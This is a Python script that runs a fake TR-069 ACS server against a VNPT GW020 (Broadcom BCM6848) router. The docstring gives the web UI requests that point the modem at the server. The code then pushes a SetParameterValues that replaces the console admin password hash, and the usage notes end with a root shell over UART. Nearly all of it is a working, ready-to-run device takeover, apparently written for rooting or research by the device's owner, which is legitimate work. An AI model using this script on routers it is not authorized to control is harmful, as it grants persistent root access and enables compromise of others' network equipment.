#!/usr/bin/env python3
"""Fake TR-069 ACS for VNPT GW020 (BCM6848, G2.16A.07RTMP2).

Sets InternetGatewayDevice.X_BROADCOM_COM_LoginCfg.AdminTelnetPasswordHash
to sha1_hex(password), which is the credential the UART console login
(/bin/consoled -> cmsCli_authenticate, authType 3) checks.

Usage:
    python3 gw020_cwmp_acs.py <console_password> [port]

Precondition — point the modem's ACS URL at this host via the (authenticated)
web UI:
    GET /tr69confg.html                    # var sessionKey='<N>'
    GET /tr69confg.cgi?tr69cInformEnable=1&tr69cInformInterval=10\
&tr69cAcsURL=http%3A%2F%2F<this-host>%3A8080&tr69cAcsUser=admin\
&tr69cAcsPwd=acspass&tr69cConnReqUser=admin&tr69cConnReqPwd=connpass\
&tr69cNoneConnReqAuth=1&tr69cDebugEnable=0&tr69cBoundIfName=LAN\
&sessionKey=<N>

The modem then POSTs cwmp:Inform every 10 s. This server replies
InformResponse and, on the CPE's next empty POST, sends SetParameterValues
with the sha1 hash (Status 0 = applied, persisted across reboot).

After that, on the UART console (/dev/ttyUSB0, 115200 8N1):
    Login:    admin
    Password: <console_password>
    >  sh              # cmsCli runs every line via /bin/sh -c -> uid 0 shell
"""

import hashlib
import http.server
import re
import socketserver
import sys
import time

NS = ('xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" '
      'xmlns:cwmp="urn:dslforum-org:cwmp-1-0" '
      'xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" '
      'xmlns:xsd="http://www.w3.org/2001/XMLSchema" '
      'xmlns:soap-enc="http://schemas.xmlsoap.org/soap/encoding/"')

PARAM = 'InternetGatewayDevice.X_BROADCOM_COM_LoginCfg.AdminTelnetPasswordHash'

STATE = {'counter': int(time.time()) & 0xffff, 'set_sent': False, 'done': False}


def env(body, ident):
    return ('<?xml version="1.0" encoding="UTF-8"?>\n'
            f'<soap:Envelope {NS}><soap:Header>'
            f'<cwmp:ID soap:mustUnderstand="1">{ident}</cwmp:ID>'
            f'</soap:Header><soap:Body>{body}</soap:Body></soap:Envelope>')


def log(msg):
    print(time.strftime('%H:%M:%S'), msg, flush=True)


class Handler(http.server.BaseHTTPRequestHandler):
    protocol_version = 'HTTP/1.1'

    def log_message(self, *a):
        pass

    def _reply(self, xml, code=200):
        data = xml.encode() if xml else b''
        self.send_response(code)
        self.send_header('Content-Type', 'text/xml; charset=utf-8')
        self.send_header('Content-Length', str(len(data)))
        self.end_headers()
        if data:
            self.wfile.write(data)

    def do_GET(self):
        self._reply('<html>cwmp ok</html>')

    def do_POST(self):
        n = int(self.headers.get('Content-Length', 0) or 0)
        body = self.rfile.read(n) if n else b''
        txt = body.decode('utf-8', 'replace')

        if not body.strip():
            # CPE finished its POST — use this response to carry our request.
            if not STATE['set_sent']:
                STATE['set_sent'] = True
                STATE['counter'] = (STATE['counter'] + 1) & 0xffffffff
                req = env(
                    '<cwmp:SetParameterValues>'
                    '<ParameterList soap:arrayType="cwmp:ParameterValueStruct[1]">'
                    '<ParameterValueStruct>'
                    f'<Name>{PARAM}</Name>'
                    f'<Value xsi:type="xsd:string">{SCRIPT_HASH}</Value>'
                    '</ParameterValueStruct>'
                    '</ParameterList><ParameterKey>k1</ParameterKey>'
                    '</cwmp:SetParameterValues>', STATE['counter'])
                log('SEND SetParameterValues %s = %s' % (PARAM, SCRIPT_HASH))
                self._reply(req)
            else:
                self._reply('', 204)
            return

        if 'cwmp:Inform' in txt and 'InformResponse' not in txt:
            m = re.search(r'<cwmp:ID[^>]*>([^<]+)</cwmp:ID>', txt)
            ident = m.group(1) if m else '1'
            log('INFORM id=%s' % ident)
            self._reply(env('<cwmp:InformResponse><MaxEnvelopes>1</MaxEnvelopes>'
                            '</cwmp:InformResponse>', ident))
            return

        if 'SetParameterValuesResponse' in txt:
            m = re.search(r'<Status>\s*(\d+)', txt)
            status = m.group(1) if m else '?'
            log('SetParameterValuesResponse Status=%s' % status)
            if status == '0':
                STATE['done'] = True
            self._reply('', 204)
            return

        if 'Fault' in txt:
            log('FAULT: ' + ' '.join(txt.split())[:500])
            self._reply('', 204)
            return

        log('OTHER len=%d: %s' % (len(txt), ' '.join(txt.split())[:200]))
        self._reply('', 204)


class Server(socketserver.ThreadingMixIn, http.server.HTTPServer):
    allow_reuse_address = True
    daemon_threads = True


if __name__ == '__main__':
    if len(sys.argv) < 2:
        sys.exit(__doc__)
    password = sys.argv[1]
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 8080
    SCRIPT_HASH = hashlib.sha1(password.encode()).hexdigest()
    log('console password: %s -> sha1 %s' % (password, SCRIPT_HASH))
    with Server(('0.0.0.0', port), Handler) as srv:
        log('listening on 0.0.0.0:%d' % port)
        srv.serve_forever()
